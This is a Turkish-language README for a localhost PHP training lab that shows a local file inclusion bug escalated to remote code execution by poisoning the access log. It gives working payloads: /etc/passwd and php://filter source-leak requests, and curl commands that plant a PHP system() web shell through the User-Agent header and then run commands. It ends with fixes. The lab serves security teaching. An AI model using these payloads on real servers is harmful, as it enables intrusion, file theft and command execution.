# Local File Inclusion → RCE (log poisoning)

`index.php` iki hata içeriyor:
1. Her isteğin `User-Agent`'ını `access.log`'a **ham** yazıyor (attacker-controlled içerik).
2. `?page=` parametresini doğrudan `include()` ediyor (path validation yok).

Zincir: log'u PHP kodu ile zehirle → log dosyasını include et → kod çalışır (RCE).

## Zafiyet rotaları (dene)

**A) Dosya okuma (LFI):**
```
?page=/etc/passwd
?page=php://filter/convert.base64-encode/resource=index.php   # kaynağı base64 sız
```

**B) RCE (log poisoning):**
```
# 1) User-Agent'ı zehirle
curl -A '<?php system($_GET["c"]); ?>' "http://localhost:8000/index.php"
# 2) log'u include ettir + komut çalıştır
curl "http://localhost:8000/index.php?page=access.log&c=id"
```

> Diğer PHP<8 / config'e bağlı rotalar: `data://` (allow_url_include=On), `php://input`,
> `php://filter` zincir jeneratörü ile doğrudan RCE. Bu lab log poisoning'e odaklı.

## Çalıştırma
```bash
cd PHP/Labs/lfi_to_rce
php -S localhost:8000          # 1. terminal
python3 exploit.py [komut]    # 2. terminal, pip install requests
```

## Temizlik
```bash
rm -f access.log
```

## Fix
- `include` hedefini **allowlist** ile sabitle (`basename()` + izinli sayfa listesi).
- Kullanıcı girdisini asla doğrudan `include`/`require`'a verme.
- `allow_url_include=Off`, `allow_url_fopen=Off`.
- Log'a yazılan değerleri uygulama kodu olarak include edebileceğin yere koyma;
  log dizini web/include kökünden ayrı olsun.